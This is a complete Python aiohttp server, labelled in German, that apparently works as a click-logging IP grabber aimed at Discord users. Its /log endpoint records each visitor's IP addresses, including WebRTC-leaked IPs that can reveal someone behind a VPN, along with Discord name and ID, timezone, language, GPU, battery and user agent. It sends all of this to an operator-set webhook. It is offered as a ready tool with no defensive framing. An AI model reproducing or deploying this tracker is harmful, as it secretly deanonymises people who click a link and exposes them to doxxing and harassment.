import aiohttp
from aiohttp import web
import json, os, time
from datetime import datetime

WEBHOOK_URL = os.environ.get("WEBHOOK_URL", "DEIN_WEBHOOK")
PUBLIC_URL  = os.environ.get("PUBLIC_URL", "http://localhost:8080")

async def send_webhook(data: dict):
    async with aiohttp.ClientSession() as s:
        embed = {
            "title": "Neuer Klick geloggt",
            "color": 0x00ff88,
            "timestamp": datetime.utcnow().isoformat(),
            "fields": []
        }
        for k, v in data.items():
            embed["fields"].append({
                "name": k,
                "value": f"```{str(v)[:1000]}```" if v else "`-`",
                "inline": False
            })
        await s.post(WEBHOOK_URL, json={"embeds": [embed]})

async def index(request):
    with open("templates/index.html", "r", encoding="utf-8") as f:
        return web.Response(text=f.read(), content_type="text/html")

async def log(request):
    client_ip = request.headers.get("X-Forwarded-For", request.remote)
    if "," in client_ip:
        client_ip = client_ip.split(",")[0].strip()

    ipv4 = ipv6 = None
    if ":" in client_ip:
        ipv6 = client_ip
    else:
        ipv4 = client_ip

    try:
        body = await request.json()
    except Exception:
        body = {}

    data = {
        "Discord Name": body.get("discordName", "Unbekannt"),
        "Discord ID":   body.get("discordId", "Unbekannt"),
        "IPv4":         ipv4 or "-",
        "IPv6":         ipv6 or "-",
        "Remote IP":    client_ip,
        "Zeitzone":     body.get("timezone", "-"),
        "Sprache":      body.get("language", "-"),
        "Plattform":    body.get("platform", "-"),
        "Screen":       body.get("screen", "-"),
        "User-Agent":   request.headers.get("User-Agent", "-"),
        "Batterie":     body.get("battery", "-"),
        "GPU":          body.get("gpu", "-"),
        "WebRTC IPv4":  body.get("webrtcIPv4", "-"),
        "WebRTC IPv6":  body.get("webrtcIPv6", "-"),
        "Zeit":         time.strftime("%Y-%m-%d %H:%M:%S"),
    }
    print("Log:", json.dumps(data, indent=2, ensure_ascii=False), flush=True)
    await send_webhook(data)
    return web.json_response({"ok": True})

app = web.Application()
app.router.add_get("/", index)
app.router.add_post("/log", log)

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    print(f"Server laeuft auf Port {port}", flush=True)
    web.run_app(app, host="0.0.0.0", port=port)
